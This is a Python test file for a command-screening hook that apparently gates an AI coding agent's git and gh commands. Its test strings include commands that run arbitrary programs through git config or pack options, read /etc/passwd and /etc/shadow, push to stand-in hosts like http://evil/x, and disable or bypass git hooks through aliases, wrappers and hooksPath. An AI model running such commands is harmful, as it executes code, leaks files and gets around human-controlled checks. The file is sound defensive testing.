"""Tests for loop_gate.py: how the text hook reads commands, and the git hooks that judge what is committed."""
import argparse
import contextlib
import io
import json
import ntpath
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

import test_loop_gate_blind_spots as base
from helpers import SCRIPTS, accept_config, run_script, write

sys.path.insert(0, SCRIPTS)
import gate_hook_write  # noqa: E402
import loop_gate  # noqa: E402
from gate_patch import patch_gate
from helpers import person_only  # noqa: E402

UNREADABLE = base.UNREADABLE


class Parsing(base.Blind):
    """The PreToolUse hook reads the common shapes of a command; each is judged like its plain form."""

    def setUp(self):
        """Spell the folders as a bash command line must: / (bash reads an unquoted backslash as an escape)."""
        super().setUp()
        self.repo, self.tools, self.plain = (path.replace("\\", "/") for path in (self.repo, self.tools, self.plain))

    def refused_from(self, command, says="spec first", cwd=None, names_repo=False):
        """The command, run from a folder, is refused with a reason, and silent where the loop knows no repo."""
        self.assertIn(says, self.hook(command, cwd=cwd) or "", command)
        if not names_repo:
            self.assertIsNone(self.hook(command, cwd=self.plain, env=self.unknown()), command)

    def attacked(self, command, says):
        """The command is refused in the known repo, from a folder that is no repo, and where the loop knows none; the
        two `git -C` rules that hold only on a linked machine are asked there with the machine's link in place."""
        linked_only = says in ("built at run time", "can make git run a command")
        for cwd, env in ((None, None), (self.tools, None), (self.plain, None if linked_only else self.unknown())):
            self.assertIn(says, self.hook(command, cwd=cwd, env=env) or "", (command, cwd))

    def test_a_git_command_that_runs_a_program_or_writes_a_file_is_refused_in_any_repo(self):
        output, config, external = "writes a file", "can make git run a command", "runs a configured program"
        for command in ("git diff --output=x.patch", "git diff --output x.patch", "git diff HEAD~1 HEAD --output=x",
                        "git log -p --output=x", "git show --output=x HEAD", "git diff --stat --output=/any/file",
                        "git -C /tmp diff --output=/any/file", f"git -C {self.repo} diff --output x",
                        "git -C x diff --outp=y", "echo y; git diff --output=x", "git -C x diff --output=f --stat"):
            self.attacked(command, output)
        for command in ("git -C x -c core.fsmonitor='touch /srv/p; echo' status",
                        "git -c core.fsmonitor='touch p' -C x status", "git -C x -c diff.external=sh diff --ext-diff",
                        "git -ccore.pager=x -C x diff", "git -C x --config-env=core.pager=V diff", "git -Cx -cx.y=z status",
                        "git --exec-path=/tmp/x -C x status", "git -C x --exec-path status", "git -c a=b -C x add .",
                        "git -C x -c user.name=a commit -m x", "git -C x -c a=b rev-parse HEAD"):
            self.attacked(command, config)
        for command in ("git -C x diff --ext-diff", "git diff --ext-diff", "git -C /tmp diff --ext-diff HEAD",
                        "git -C x diff --no-index /etc/passwd y", "git diff --no-index a b", "git log --ext-diff -p",
                        "git show --ext HEAD"):
            self.attacked(command, external)

    def test_a_diff_log_or_show_of_a_path_outside_the_repo_and_a_git_c_built_at_run_time_are_refused(self):
        outside = "reads a file git does not track"
        for command in ("git diff /etc/passwd /etc/hosts", "git -C x diff /etc/passwd /etc/hosts",
                        "git -C /tmp diff /tmp/o1 /tmp/o2", "git diff -- /etc/passwd", "git diff ../x ../y",
                        "git -C x diff ~/a ~/b", "git log -p -- ../x", "git show HEAD -- /etc/hosts",
                        f"git -C {self.repo} diff /etc/passwd /etc/hosts", f"git -C {self.repo} diff ../a ../b",
                        "git diff HEAD /etc/passwd"):
            self.attacked(command, outside)
        built = "built at run time"
        for command in ("git -C x $(echo -c) a=b status", "git -C x `echo -c` a=b status", "git -C x {-c,a=b} status",
                        "git -C x diff $(echo --output=f)", "git -C x diff `echo --output=f`",
                        "git -C x -c$(echo a=b) status", "git -C x status {--output,b}"):
            self.attacked(command, built)

    def test_a_dollar_brace_or_a_dollar_anywhere_but_the_c_folder_of_a_git_c_command_is_refused(self):
        built = "built at run time"
        for command in ("git -C x ${x}-c core.fsmonitor='touch /srv/p' status", "git -C x diff ${x:-}--output=/srv/p",
                        "git -C x ${x}-c core.fsmonitor=x add .", "git -C x ${x}-c core.fsmonitor=x commit -m y",
                        "git -C x ${y}-c core.fsmonitor=x push", "git -C x pull ${x}--upload-pack=sh",
                        "git -C x rev-parse ${x}--git-dir", "git -C x add $x", "git -C x commit -m $y", "git -C x log $1",
                        "git -C x diff HEAD -- ${x}", "git -C x status `id`", "git -C x add -- a$b"):
            self.attacked(command, built)

    def test_the_c_value_must_be_a_plain_path(self):
        built = "built at run time"
        for command in ("git -C {.,-c} 'core.fsmonitor=touch /srv/P; echo' add -A", "git -C {.,-c} x add -A",
                        "git -C $(echo x -c core.fsmonitor='touch /srv/P') add -A", "git -C $NOPE_X add -A",
                        "git -C ${NOPE_X} commit -m y", 'git -C "$NOPE_X" commit -m y', "git -C '$NOPE_X' push",
                        "git -C `echo x` pull", "git -C x{y} rev-parse HEAD", "git -C{.,-c} x add -A", "git -C ./$NOPE_X/y add -A"):
            self.attacked(command, built)
        for command in ('git -C "C:/Users/a b/x" rev-parse HEAD', f"git -C {self.repo} add -- a b",
                        f"git -C {self.repo} commit -m '[001] T01: export'", f"git -C '{self.repo}' pull --no-rebase"):
            self.assertNotIn(built, self.hook(command) or "", command)

    def test_a_program_or_address_given_to_fetch_pull_push_or_ls_remote_is_refused(self):
        pack = "runs the program it names"
        for command in ("git -C x pull --upload-pack='sh -c id' origin", "git -C x pull --upload-pack 'sh -c id' origin",
                        "git -C x push --receive-pack=CMD origin", "git push --exec=CMD origin HEAD", "git fetch --upload-pack=CMD",
                        "git ls-remote --upload-pack=CMD origin", "git -C x push --rece=CMD origin", "git push --ex CMD origin",
                        "git pull --upl=CMD origin"):
            self.attacked(command, pack)
        remote = "name a remote the repo has"
        for command in ("git -C x pull http://evil/x", "git push http://evil/x HEAD", "git -C x push git@evil:x/y.git HEAD",
                        "git push ../elsewhere HEAD", "git fetch /srv/other", "git ls-remote https://evil/x", "git push --repo=http://evil/x",
                        "git push -u evil HEAD", "git pull -s ours ssh://evil/x", "git push --force-with-lease evil/x main"):
            self.attacked(command, remote)
        for command in ("git push", "git push origin HEAD", "git push -u origin HEAD", "git fetch", "git fetch origin main",
                        "git pull --no-rebase", "git pull origin main", "git ls-remote origin loop/001-export",
                        f"git -C {self.repo} pull --no-rebase", "git push --force-with-lease origin HEAD",
                        f"git -C {self.repo} fetch --prune origin", "git ls-remote --heads origin"):
            out = self.hook(command, cwd=self.repo) or ""
            self.assertNotIn(pack, out, command)
            self.assertNotIn(remote, out, command)

    def test_every_prefix_of_a_pack_option_and_an_operand_after_dashes_are_judged(self):
        pack, remote = "runs the program it names", "name a remote the repo has"
        for command in ("git ls-remote origin loop/x --u=CMD", "git ls-remote origin loop/x --up=CMD",
                        "git -C x ls-remote origin loop/x --u=CMD", "git ls-remote --u CMD origin", "git push origin HEAD --r=CMD",
                        "git push origin HEAD --re=CMD", "git pull --e=CMD", "git fetch origin --ex=CMD"):
            self.attacked(command, pack)
        for command in ("git -C x push -- ../o main", "git pull -- ../o", "git fetch -- ../o", "git ls-remote -- ../o",
                        "git push --rep=/srv/x main", "git push --rep /srv/x main", "git push --repo /srv/x", "git push -- http://e/x"):
            self.attacked(command, remote)
        self.assertIn(remote, self.hook("git push --rep=origin main", cwd=self.repo) or "")
        for command in ("git push -- origin main", "git ls-remote -- origin loop/x", "git push --rep=origin origin main", "git ls-remote origin loop/x"):
            out = self.hook(command, cwd=self.repo) or ""
            self.assertNotIn(pack, out, command)
            self.assertNotIn(remote, out, command)

    def test_git_dir_work_tree_and_namespace_are_refused_in_every_git_command(self):
        repo_option = "moves the repo the command acts on"
        top = f"git -C {self.tools} --git-dir={self.repo}/.git --work-tree={self.tools}"
        for command in (f"{top} push origin loop/001-export:main", f"{top} commit -m x", f"{top} pull", f"{top} add -A",
                        f"git -C {self.tools} --git-dir {self.repo}/.git push origin HEAD", "git --work-tree x status",
                        "git --work-tree=x diff", "git --namespace=n push", "git --namespace n fetch", "git --git-dir=.git log",
                        "git --git=.git log", "git --wor=x status", "git --names=n push", "git -C x --git-dir=y rev-parse HEAD",
                        "GIT_DIR=.git git status", "GIT_WORK_TREE=x git status", "GIT_NAMESPACE=n git push",
                        "export GIT_DIR=.git; git status", "env GIT_WORK_TREE=x git commit -m x"):
            self.attacked(command, repo_option if "GIT_" not in command else "VAR=value assignment")
        for command in ("git -C x status", "git --no-pager log -1", "git -P diff", "git -C x rev-parse --git-dir",
                        "git rev-parse --git-dir", "git diff -- --git-dir"):
            self.assertNotIn(repo_option, self.hook(command, cwd=self.repo) or "", command)

    def test_git_c_of_a_dot_git_folder_or_a_path_inside_one_is_refused(self):
        inside = "acts on no work tree"
        git_dir = os.path.join(self.repo, ".git")
        for folder in (git_dir, git_dir + "/", os.path.join(git_dir, "refs"), os.path.join(git_dir, "hooks"),
                       os.path.join(self.repo, "src", "..", ".git"), os.path.join(git_dir, "refs", "heads", "..")):
            for command in ("push origin loop/001-export:main", "commit -m x", "pull", "status", "rev-parse HEAD"):
                self.attacked(f"git -C {folder} {command}", inside)
        self.attacked("git -C x -C ../.git push origin HEAD", inside)
        for command in (f"git -C {self.repo} status", f"git -C {self.repo} push origin HEAD", "git -C .gitx status",
                        f"git -C {self.repo}/src status", "git -C x/.github status", "git status"):
            self.assertNotIn(inside, self.hook(command, cwd=self.repo) or "", command)

    def test_a_git_dir_or_work_tree_is_resolved_before_the_repo_is_judged(self):
        self.dirty()
        link = os.path.join(self.tools, "dotgit")
        tree = os.path.join(self.tools, "tree")
        try:
            os.symlink(os.path.join(self.repo, ".git"), link)
            os.symlink(self.repo, tree)
        except (OSError, NotImplementedError):
            link = tree = None
        forms = [f"GIT_DIR={self.repo}/.git/. git commit -m x", f"GIT_DIR={self.repo}/x/../.git git commit -m x",
                 f"git --git-dir={self.repo}/.git/. commit -m x", f"GIT_WORK_TREE={self.repo}/./src/.. git commit -m x"]
        if link:
            forms += [f"GIT_DIR={link} git commit -m x", f"GIT_WORK_TREE={tree} git commit -m x"]
        for command in forms:
            self.assertIn("spec first", self.hook(command, cwd=self.tools) or "", command)

    def test_a_commit_message_file_outside_the_repo_is_refused(self):
        file = "reads a file git does not track"
        for command in ("git -C x commit -F /etc/shadow", "git commit --file=/etc/passwd", "git commit --template=/etc/passwd",
                        "git commit -t /etc/passwd", "git commit -F ../x", "git commit -aF/etc/shadow", "git commit --fil /etc/shadow",
                        "git commit -m x --file ~/secret", f"git -C {self.tools} commit -F {self.tools}/m"):
            self.attacked(command, file)
        inside = self.repo + "/msg.txt"
        for command in (f"git -C {self.repo} commit -F {inside}", "git commit -F msg.txt", "git commit -F - <<'EOF'\nx\nEOF",
                        "git commit -m x", f"git commit --file={inside}", f"git -C {self.repo} commit -t msg.txt"):
            self.assertNotIn(file, self.hook(command, cwd=self.repo) or "", command)

    def test_a_variable_assignment_before_a_git_command_is_refused(self):
        env = "VAR=value assignment"
        for command in ("GIT_SSH_COMMAND='sh -c id' git -C x push", "GIT_SSH_COMMAND=x git push", "env GIT_SSH_COMMAND=x git push",
                        "FOO=1 git status", "export GIT_SSH_COMMAND='sh -c id'; git push", "A=b git -C x add -A",
                        "GIT_EXTERNAL_DIFF=x git diff"):
            self.attacked(command, env)
        for command in ("git push", "git -C x status", "echo a=b", "FOO=1 echo x",
                        "GIT_TERMINAL_PROMPT=0 git fetch origin", "env GIT_TERMINAL_PROMPT=0 git push origin HEAD"):
            self.assertNotIn(env, self.hook(command, cwd=self.repo) or "", command)

    def test_a_diff_of_two_paths_in_a_folder_that_is_no_work_tree_is_refused_and_one_in_a_repo_passes(self):
        outside = "reads a file git does not track"
        for command in ("git -C /etc diff passwd hosts", f"git -C {self.tools} diff a b", "git -C /nonexistent diff a b",
                        f"git -C {self.tools} diff -- a b", f"git -C {self.tools} diff --stat a b c"):
            self.attacked(command, outside)
        for command in (f"git -C {self.repo} diff a b", f"git -C {self.repo} diff main HEAD", "git -C /etc diff passwd",
                        f"git -C {self.tools} diff HEAD", f"git -C {self.tools} status"):
            self.assertNotIn(outside, self.hook(command) or "", command)
        self.assertNotIn(outside, self.hook("git diff main HEAD", cwd=self.repo) or "")

    def test_a_path_that_is_the_repo_root_itself_is_inside_the_repo(self):
        for command in (f"git -C {self.repo} diff -- {self.repo}", f"git diff -- {self.repo}", f"git -C {self.repo} diff -- {self.repo}/",
                        f"git -C {self.repo} diff main HEAD -- {self.repo}", f"git -C {self.repo}/src diff -- {self.repo}"):
            self.assertIsNone(self.hook(command, cwd=self.repo), command)

    def test_a_hook_event_that_starts_with_a_byte_order_mark_is_judged(self):
        payload = {"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {"command": "git diff --output=x.patch"},
                   "cwd": self.repo}
        done = subprocess.run([sys.executable, os.path.join(SCRIPTS, "loop_gate.py"), "hook"], capture_output=True,
                              input=b"\xef\xbb\xbf" + json.dumps(payload).encode("utf-8"), check=False,
                              env={**os.environ, **self.env})
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertIn("writes a file", json.loads(done.stdout)["permissionDecisionReason"])

    def test_paths_inside_the_repo_and_ranges_stay_silent(self):
        inside = self.repo + "/src/export.py"
        for command in (f"git -C {self.repo} diff -- {inside}", f"git -C {self.repo} diff main HEAD -- src",
                        f"git -C {self.repo} diff main..HEAD", f"git -C {self.repo} diff main...HEAD",
                        "git diff HEAD~1..HEAD", "git diff HEAD~1 HEAD -- src/export.py", "git log -p -1 -- src",
                        f"git diff -- {inside}", f"git -C {self.repo} diff ../{os.path.basename(self.repo)}/src"):
            self.assertIsNone(self.hook(command, cwd=self.repo), command)

    def test_the_git_forms_the_skills_write_stay_silent(self):
        for command in ("git diff", "git diff --stat", "git diff --name-only HEAD~1 HEAD", "git diff HEAD~1 HEAD -- src",
                        "git diff --output-indicator-new=+", "git diff -- --output", "git diff -- --output=x --ext-diff",
                        "git diff --no-color --no-renames HEAD", "git log -p -1", "git log --format=%H -1",
                        "git show HEAD", "git status --short", f"git -C {self.repo} diff --stat",
                        f"git -C {self.repo} status --short", f"git -C {self.repo} rev-parse HEAD",
                        f"git -C {self.repo} diff main HEAD", f"git -C {self.repo} ls-tree -r HEAD",
                        "git ls-tree -r HEAD", "git diff HEAD > /dev/null", "git merge-base HEAD main",
                        "git fetch origin", "git ls-remote origin loop/001-export", "git -C x -C y status",
                        "git --no-pager diff", "git -P log -1", "git -C /tmp/some-dir status --short",
                        "git -c user.name=a status", "git -c push.default=simple push", "git -c core.fsmonitor=true status"):
            self.assertIsNone(self.hook(command), command)

    def test_cd_and_pushd_options_are_skipped_when_finding_the_folder(self):
        self.dirty()
        for command in ("cd -P . && git commit -m x", "cd -L . && git commit -m x", "cd -- . && git commit -m x"):
            self.refused_from(command)
        for form in ("cd -P {}", "cd -L {}", "cd -- {}", "cd -P -- {}", "pushd -n {}", "pushd -- {}"):
            self.refused_from(form.format(self.repo) + " && git commit -m x", cwd=self.tools, names_repo=True)
        self.assertIsNone(self.hook(f"cd -P {self.tools} && git commit -m x"))

    def test_shell_options_are_parsed_before_the_script_or_the_command_string(self):
        commits = self.script("commits.sh", "git commit -m wip\n")
        quiet = self.script("quiet.sh", "echo hi\n")
        self.dirty()
        for form in ("bash -euo pipefail {}", "bash -o errexit {}", "bash -e -o pipefail -x {}", "sh -eu {}",
                     "bash -O extglob {}", "bash --norc {}", "bash -- {}"):
            self.refused_from(form.format(commits))
            self.assertIsNone(self.hook(form.format(quiet)), form)
        for command in ("bash -c -e 'git commit -m x'", "sh -ec 'git commit -m x'", "bash -ce 'git commit -m x'",
                        "bash -o pipefail -c 'git commit -m x'", "bash -euo pipefail -c 'git commit -m x'",
                        "zsh -lc 'git commit -m x'", "bash -c -- 'git commit -m x'"):
            self.refused_from(command)
        for command in ("bash -c -e 'echo hi'", "sh -ec 'ls'", "bash -euo pipefail -c 'make'"):
            self.assertIsNone(self.hook(command), command)

    def test_wrappers_are_unwrapped_with_their_options_even_by_absolute_path(self):
        self.dirty()
        commands = (
            "nice git commit -m x", "nice -n 5 git commit -m x", "nice -10 git commit -m x",
            "/usr/bin/nice git commit -m x",
            "ionice -c2 -n7 git commit -m x", "ionice -c 3 git commit -m x", "setsid git commit -m x",
            "setsid -w git commit -m x", "stdbuf -oL git commit -m x", "stdbuf -o L -e0 git commit -m x",
            "chrt -f 10 git commit -m x", "chrt --batch 0 git commit -m x", "taskset 0x3 git commit -m x",
            "taskset -c 0,1 git commit -m x", "/usr/bin/env git commit -m x", "/usr/bin/env -u HOME git commit -m x",
            "/usr/bin/time git commit -m x", "/usr/bin/time -f %e git commit -m x",
            "/opt/tools/sudo -u root git commit -m x",
            "timeout 5 git commit -m x", "timeout -s KILL 5m git commit -m x",
            "nice -n 5 ionice -c3 setsid git commit -m x",
            "/usr/bin/env nice /usr/bin/time -p git commit -m x",
        )
        for command in commands:
            self.refused_from(command)
        for command in ("nice make", "ionice -c3 pytest -q", "taskset -c 0 make -j2", "/usr/bin/time -p make",
                        "timeout 5 git status", "chrt -f 10 git log -1", "setsid git fetch origin"):
            self.assertIsNone(self.hook(command), command)

    def test_a_merge_cherry_pick_revert_am_and_ref_move_are_commit_events(self):
        self.dirty()
        events = ("git merge feature", "git merge --ff-only feature", "git merge --no-ff -m x feature",
                  "git merge --continue", "git cherry-pick abc123", "git cherry-pick --continue", "git revert HEAD",
                  "git revert --no-edit HEAD~1", "git rebase --continue", "git rebase --skip", "git rebase main",
                  "git rebase HEAD~1", "git rebase -i main", "git am fix.patch", "git am --continue",
                  "git commit-tree HEAD^{tree} -p HEAD -m x", "git update-ref HEAD abc123",
                  "git update-ref -m moved HEAD abc123", "git update-ref refs/heads/loop/001-export abc123",
                  "git -C . merge feature", "git update-ref --stdin")
        for command in events:
            self.refused_from(command)
        quiet = ("git merge --abort", "git merge --quit", "git cherry-pick --abort", "git revert --abort",
                 "git rebase --abort", "git rebase --quit", "git rebase --edit-todo", "git am --abort", "git stash pop",
                 "git stash apply", "git stash",
                 "git update-ref refs/heads/other abc123",
                 "git update-ref refs/tags/v1 abc123", "git merge-base HEAD main")
        for command in quiet:
            self.assertIsNone(self.hook(command), command)
        # V1A-1: deleting a loop ref is a rewrite of it
        self.assertIn("rewrites", self.hook("git update-ref -d refs/heads/loop/001-export"))
        for command in ("git merge --no-verify feature", "git am --no-verify x.patch"):
            self.assertIn("skips git hooks", self.hook(command) or "", command)

    def test_an_alias_defined_in_the_same_command_is_expanded(self):
        self.dirty()
        for command in ("git config alias.ci commit && git ci -m x",
                        "git config alias.sc '!git commit -am' && git sc x", "git config alias.m merge; git m feature",
                        "git -c user.name=a config alias.ci commit; git ci"):
            self.refused_from(command)
        # round 6 (B2): the account's config is refused wherever the hook runs, and the alias still counts here
        command = "git config --global alias.zz 'commit -am' ; git zz x"
        self.assertIn("spec first", self.hook(command) or "", command)
        self.assertIn("account git config", self.hook(command, cwd=self.plain, env=self.unknown()) or "", command)
        self.git("config", "alias.old", "commit")
        self.assertIn("spec first", self.hook("git old -m x"))
        for command in ("git config alias.st status && git st", "git config alias.ci commit", "git config alias.ci",
                        "git config --get alias.ci"):
            self.assertIsNone(self.hook(command), command)

    def test_a_gh_alias_defined_in_the_same_command_is_expanded(self):
        for command in ("gh alias set mm 'pr merge' && gh mm 12", "gh alias set -s ship 'gh pr merge 12' && gh ship",
                        "gh alias set --shell ship 'gh pr merge 12'; gh ship",
                        "gh alias set a 'pr merge 12'; gh a --squash"):
            self.refused_from(command, says="could not find which branch")
        self.git("checkout", "-q", "main")
        self.env["FAKE_GH_HEAD"] = "loop/001-export"
        self.assertIn("Run it from the branch", self.hook("gh alias set mm 'pr merge' && gh mm 12"))
        viewing = self.hook("gh alias set v 'pr view' && gh v 12")  # V1A-2: refused as a gh alias set, not judged
        self.assertIn("Only a person sets gh aliases", viewing)
        self.assertNotIn("Run it from the branch", viewing)
        self.assertIsNone(self.hook("gh alias list"))

    @person_only
    def test_the_loops_git_hooks_may_only_be_changed_by_a_person(self):
        says = "may only be changed by a person"
        command = "git config --global core.hooksPath .githooks"  # round 6 (B2): refused elsewhere too, as the account's
        self.assertIn(says, self.hook(command) or "", command)
        self.assertIn("account git config", self.hook(command, cwd=self.plain, env=self.unknown()) or "", command)
        for command in ("git config core.hooksPath /dev/null",
                        "git config --local core.hookspath x", "git config --unset core.hooksPath",
                        "git -C . config core.hooksPath x", "git config --add core.hooksPath x"):
            self.refused_from(command, says=says)
        for command in ("rm .git/hooks/pre-commit", "rm -f .git/hooks/pre-push", "rm -rf .git/hooks", "rm -rf .git",
                        "mv .git/hooks/pre-commit ../x", "mv x .git/hooks/pre-push", "chmod -x .git/hooks/pre-commit",
                        "chmod a-x .git/hooks/pre-push", "chmod 644 .git/hooks/pre-push",
                        "chmod u=rw .git/hooks/commit-msg",
                        f"rm {self.repo}/.git/hooks/pre-commit", "cd src && rm ../.git/hooks/pre-commit", "rm -rf ."):
            self.refused_from(command, says=says)
        self.assertIn(says, self.hook(f"rm {self.repo}/.git/hooks/pre-commit", cwd=self.tools) or "")
        self.git("config", "core.hooksPath", "tracked-hooks")
        accept_config(self.repo, self.env)  # a person's change, recorded as the read-back asks (W2-06c)
        for command in ("rm tracked-hooks/pre-commit", "chmod -x tracked-hooks/pre-push"):
            self.assertIn(says, self.hook(command) or "", command)
        self.git("config", "--unset", "core.hooksPath")
        for command in ("git config core.hooksPath", "git config --get core.hooksPath", "git config user.name x",
                        "rm src/export.py", "chmod +x .git/hooks/pre-commit", "chmod 755 .git/hooks/pre-push",
                        "mv src/a.py src/b.py", "rm -rf build", "ls .git/hooks"):
            self.assertIsNone(self.hook(command), command)

    def test_a_graphql_merge_is_judged_as_a_merge(self):
        mutation = 'mutation { mergePullRequest(input: {pullRequestId: "PR_x"}) { clientMutationId } }'
        merge = f"gh api graphql -f query='{mutation}'"
        auto = "gh api graphql -f query='mutation { enablePullRequestAutoMerge(input: {pullRequestId: \"x\"}) { x } }'"
        for command in (merge, auto, merge.replace("gh api graphql", "gh api -X POST graphql")):
            self.refused_from(command, says=UNREADABLE)
        write(self.repo, "m.graphql", mutation)
        self.refused_from("gh api graphql -F query=@m.graphql", says=UNREADABLE)
        self.refused_from("gh api graphql --input m.graphql", says=UNREADABLE)
        self.git("checkout", "-q", "main")
        self.env["FAKE_GH_HEAD"] = "loop/001-export"
        named = merge.replace("PR_x", "https://github.com/o/r/pull/12")
        self.assertIn(UNREADABLE, self.hook(named) or "")  # GROK-3: a pull/N in the text no longer picks the branch
        self.git("checkout", "-q", "loop/001-export")
        for command in ("gh api graphql -f query='{ viewer { login } }'", "gh api repos/o/r/pulls/5", "gh api graphql",
                        "gh api graphql -f query='query { repository(owner: \"o\", name: \"r\") { id } }'"):
            self.assertIsNone(self.hook(command), command)

    def test_a_command_substitution_or_backticks_in_an_argument_is_judged_as_a_command(self):
        self.dirty()
        commands = ('echo "$(git commit -m x)"', "x=`git commit -m x`", "echo `git commit -m x`",
                    'echo "a $(echo "$(git commit -m x)")"', 'echo "$(cd . && git commit -m x)"',
                    'git status "$(git commit -m x)"', 'x="$(git merge feature)"; echo $x',
                    'echo "$(git push --no-verify)"')
        for command in commands:
            self.assertIn("skips git hooks" if "push" in command else "spec first", self.hook(command) or "", command)
            self.assertIsNone(self.hook(command, cwd=self.plain, env=self.unknown()), command)
        self.assertIn("could not find which branch", self.hook('echo "$(gh pr merge 12)"') or "")
        for command in ('echo "$(git status)"', "echo '$(git commit -m x)'", 'echo "$(date)"', "x=`pwd`; echo $x",
                        'git log --format="$(echo %h)"'):
            self.assertIsNone(self.hook(command), command)

    def test_git_dir_and_git_work_tree_that_name_a_folder_find_the_repo(self):
        self.dirty()
        for command in (f"GIT_DIR={self.repo}/.git git commit -m x", f"GIT_WORK_TREE={self.repo} git commit -m x",
                        f"export GIT_DIR={self.repo}/.git; git commit -m x",
                        f"env GIT_WORK_TREE={self.repo} git commit -m x",
                        f"GIT_DIR={self.repo}/.git GIT_WORK_TREE={self.repo} git commit -m x",
                        f"G={self.repo}; GIT_WORK_TREE=$G git commit -m x"):
            self.assertIn("spec first", self.hook(command, cwd=self.tools) or "", command)
        self.assertIn("VAR=value assignment", self.hook(f"GIT_DIR={self.plain}/.git git commit -m x", cwd=self.tools))
        self.assertIn(UNREADABLE, self.hook("GIT_DIR=$NOWHERE/.git git commit -m x") or "")
        self.assertIn("VAR=value assignment", self.hook(f"GIT_DIR={self.repo}/.git git status", cwd=self.tools))

    def test_a_cd_built_by_a_substitution_then_a_commit_is_refused_as_unreadable_and_the_idiom_is_not(self):
        for command in ('cd "$(echo $R)" && git commit -m x', 'cd "$(dirname "$X")"; git push origin HEAD',
                        "cd `echo $R` && gh pr merge 12", 'pushd "$(echo $R)" && git commit -m x'):
            self.refused_from(command, says=UNREADABLE)
        for command in ('cd "$(git rev-parse --show-toplevel)" && git status', 'cd "$(echo $R)" && ls',
                        'cd "$(echo $R)" && git log -1', 'cd "$(echo $R)" && pytest'):
            self.assertIsNone(self.hook(command), command)

    def test_a_trap_a_coproc_and_a_brace_list_that_name_git_are_refused_as_unreadable(self):
        for command in ("trap 'git commit -m x' EXIT", "coproc git commit -m x", "{git,commit,-m,x}",
                        "git {commit,status} -m x", "gh pr {merge,view} 12"):
            self.refused_from(command, says=UNREADABLE)
        for command in ("trap 'rm -f tmp' EXIT", "echo {a,b}", "ls {a,b}.txt", "cp x.{py,bak}", "git log -- {a,b}"):
            self.assertIsNone(self.hook(command), command)

    def test_a_shell_fed_a_file_that_can_be_read_is_judged_like_a_script(self):
        commits = self.script("commits.sh", "git add -A\ngit commit -m wip\n")
        quiet = self.script("quiet.sh", "echo hi\n")
        self.dirty()
        for form in ("bash < {}", "sh < {}", "bash -s < {}", "cat {} | bash", "cat {} | sh -s",
                     "source /dev/stdin < {}",                     "bash -euo pipefail < {}"):
            self.refused_from(form.format(commits))
            self.assertIsNone(self.hook(form.format(quiet)), form)
        self.assertIsNone(self.hook("bash < /nonexistent/x.sh"))
        self.assertIsNone(self.hook("cat nothing.txt | sh"))
        self.assertIn(UNREADABLE, self.hook("echo 'git commit -m x' | bash") or "")

    def test_the_reviewers_everyday_forms_stay_silent(self):
        write(self.repo, "src/more.py", "y = 2\n")
        write(self.repo, "msg.txt", "[001] T02: more\n")
        commands = (
            'for f in a b; do git add "$f"; done; git commit -m "x"', 'git commit -F "$MSGFILE"', 'pytest -k "$EXPR"',
            'git log --format="$FMT"', "gh pr view", "gh pr checks", "gh run watch",
            "git commit -F - <<'EOF'\n[001] T02: more\n\nbody\nEOF", 'git commit -m "$(cat msg.txt)"',
            "git commit -m \"$(cat <<'EOF'\n[001] T02: more\nEOF\n)\"", "cd -P . && git status", "cd -- src && ls",
            "pushd -n src", "nice make test", "bash -euo pipefail -c 'make'", "sh -ec 'ls'", "timeout 60 pytest -q",
            "git merge --abort", "git stash pop", "git stash apply", "git config core.hooksPath",
            "gh api graphql -f query='{ viewer { login } }'", 'cd "$(git rev-parse --show-toplevel)" && git status',
            'echo "$(git status --short)"', "ls .git/hooks", "chmod +x scripts/run.sh", "rm -f tmp.txt",
            "git commit-tree --help",
        )
        for command in commands:
            self.assertIsNone(self.hook(command), command)

    def test_B2_a_program_name_loses_its_folders_and_its_exe_cmd_or_bat(self):
        table = {"git": "git", "git.exe": "git", "GIT.EXE": "git", "Git.Exe": "git", "git.cmd": "git",
                 "gh.bat": "gh", "C:\\Program Files\\Git\\cmd\\git.exe": "git", "/usr/bin/git": "git",
                 "..\\bin\\gh.cmd": "gh", "./git": "git", "bash.exe": "bash", "C:/Git/usr/bin/RM.EXE": "rm",
                 "git.sh": "git.sh", "mygit": "mygit", "Git": "git", "GH": "gh",
                 "Make": "make" if os.name == "nt" else "Make", "{": "{"}  # a file system that folds case runs Make as make
        for word, name in table.items():
            self.assertEqual(loop_gate.program_name(word), name, word)

    def test_B2_git_exe_gh_exe_and_programs_named_with_backslashes_are_judged_like_git_and_gh(self):
        self.dirty()
        for command in ("git.exe commit -m x", "GIT.EXE commit -am x", "git.cmd commit -m x",
                        "'C:\\Program Files\\Git\\cmd\\git.exe' commit -m x", "\"C:\\Git\\bin\\git.exe\" commit -m x",
                        "env.exe git.exe commit -m x", "sudo.exe -u me git commit -m x", "nice.exe git commit -m x",
                        "bash.exe -c 'git.exe commit -m x'", "sh.exe -c \"git commit -m x\"",
                        "eval.exe 'git commit -m x'",
                        "xargs.exe git commit -m x", "git.exe -c core.hooksPath=/dev/null commit -m x",
                        "git.exe merge feature", "git.exe config alias.ci commit && git.exe ci -m x"):
            self.refused_from(command)
        for command in ("git.exe commit --no-verify -m x", "git.exe push --no-verify"):
            self.refused_from(command, says="skips git hooks")
        for command in ("gh.exe pr merge --squash", "gh.cmd pr create --fill",
                        "GH.EXE api -X PUT repos/o/r/pulls/5/merge"):
            self.refused_from(command, says="spec first")
        for command in ("rm.exe .git/hooks/pre-commit", "mv.exe .git/hooks/pre-push x",
                        "chmod.exe -x .git/hooks/pre-commit", "cp.exe /bin/true .git/hooks/pre-commit",
                        "TEE.EXE .git/hooks/pre-push"):
            self.refused_from(command, says="may only be changed by a person")
        for command in ("git.exe status", "git.exe log --oneline", "gh.exe pr view", "git.exe config user.name x",
                        "rm.exe src/other.py", "C:\\Python\\python.exe -m unittest", "make.exe test"):
            self.assertIsNone(self.hook(command), command)

    def test_B2_words_keep_the_backslashes_of_a_windows_path_and_the_shell_escapes_that_matter(self):
        def win(text):
            """Split the text as the gate does on Windows."""
            return loop_gate.words(text, windows=True)

        self.assertEqual(win(r"cd C:\Users\me\sandbox\production"), ["cd", "C:\\Users\\me\\sandbox\\production"])
        self.assertEqual(loop_gate.words(r"cd C:\Users\me", windows=False), ["cd", "C:Usersme"])
        self.assertEqual(win(r"git -C C:\a\b push real HEAD"), ["git", "-C", "C:\\a\\b", "push", "real", "HEAD"])
        self.assertEqual(win(r"GIT_DIR=C:\r\.git git commit"), ["GIT_DIR=C:\\r\\.git", "git", "commit"])
